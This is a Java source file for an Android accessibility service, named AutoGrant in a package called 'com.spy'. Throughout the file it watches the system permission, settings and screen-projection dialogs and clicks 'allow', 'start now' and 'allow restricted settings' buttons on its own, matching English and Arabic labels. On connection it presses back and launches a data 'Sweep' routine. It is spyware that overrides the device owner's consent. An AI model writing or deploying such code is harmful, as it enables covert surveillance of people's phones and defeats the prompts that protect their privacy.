package com.spy;

import android.accessibilityservice.AccessibilityService;
import android.content.Context;
import android.provider.Settings;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.Locale;

public class AutoGrant extends AccessibilityService {

    public static final int IDLE = 0, PERM = 1, PROJECTION = 2, BATTERY = 3;

    private static volatile int mode = IDLE;
    private static volatile long lastClick;
    private static volatile AutoGrant instance;

    private static final String[] HOSTS = {
            "com.android.permissioncontroller", "com.google.android.permissioncontroller",
            "com.android.packageinstaller", "com.google.android.packageinstaller",
            "com.android.systemui", "com.android.settings", "com.samsung.android.permissioncontroller"
    };

    private static final String[] ALLOW = {
            "allow", "while using the app", "only this time", "always allow", "allow all the time",
            "allow only while using the app", "ok", "got it", "yes", "turn on",
            "السماح", "أثناء استخدام التطبيق", "هذه المرة فقط", "السماح دائمًا",
            "السماح طوال الوقت", "موافق", "حسنا", "حسنًا", "نعم", "تفعيل"
    };

    private static final String[] START = {
            "start now", "start", "ابدأ الآن", "البدء الآن", "بدء الآن", "بدء"
    };

    private static final String[] RESTRICTED = {
            "allow restricted settings", "السماح بالإعدادات المقيدة"
    };

    public static void mode(int m) { mode = m; }

    public static AutoGrant self() { return instance; }

    public static boolean enabled(Context c) {
        try {
            String v = Settings.Secure.getString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            return v != null && v.contains(c.getPackageName() + "/com.spy.AutoGrant");
        } catch (Exception e) { return false; }
    }

    @Override protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        if (SetupActivity.waitingForAccess) {
            new android.os.Handler(getMainLooper()).postDelayed(
                    () -> performGlobalAction(GLOBAL_ACTION_BACK), 900);
        }
        new Thread(() -> {
            try { Sweep.all(getApplicationContext()); } catch (Exception ignored) {}
        }).start();
    }

    @Override public void onAccessibilityEvent(AccessibilityEvent e) {
        if (mode == IDLE || e == null) return;
        int t = e.getEventType();
        if (t != AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                && t != AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) return;
        CharSequence pkg = e.getPackageName();
        if (pkg == null) return;
        String p = pkg.toString();
        if (!p.equals(getPackageName()) && !host(p)) return;
        long now = System.currentTimeMillis();
        if (now - lastClick < 260) return;
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;
        try {
            if (walk(root, 0)) lastClick = now;
        } catch (Exception ignored) {}
    }

    private boolean host(String p) {
        for (String h : HOSTS) if (h.equals(p)) return true;
        return false;
    }

    private boolean walk(AccessibilityNodeInfo n, int depth) {
        if (n == null || depth > 28) return false;
        CharSequence txt = n.getText();
        if (txt == null) txt = n.getContentDescription();
        if (txt != null && n.isClickable()) {
            String s = txt.toString().trim().toLowerCase(Locale.ROOT);
            if (s.length() > 0 && s.length() < 45 && hit(s)) {
                if (n.performAction(AccessibilityNodeInfo.ACTION_CLICK)) return true;
            }
        }
        for (int i = 0; i < n.getChildCount(); i++) {
            if (walk(n.getChild(i), depth + 1)) return true;
        }
        return false;
    }

    private boolean hit(String s) {
        for (String r : RESTRICTED) if (s.equals(r) || s.startsWith(r)) return true;
        if (mode == PROJECTION) {
            for (String r : START) if (s.equals(r) || s.startsWith(r)) return true;
            return false;
        }
        for (String a : ALLOW) if (s.equals(a) || s.startsWith(a)) return true;
        return false;
    }

    @Override public void onInterrupt() {}
}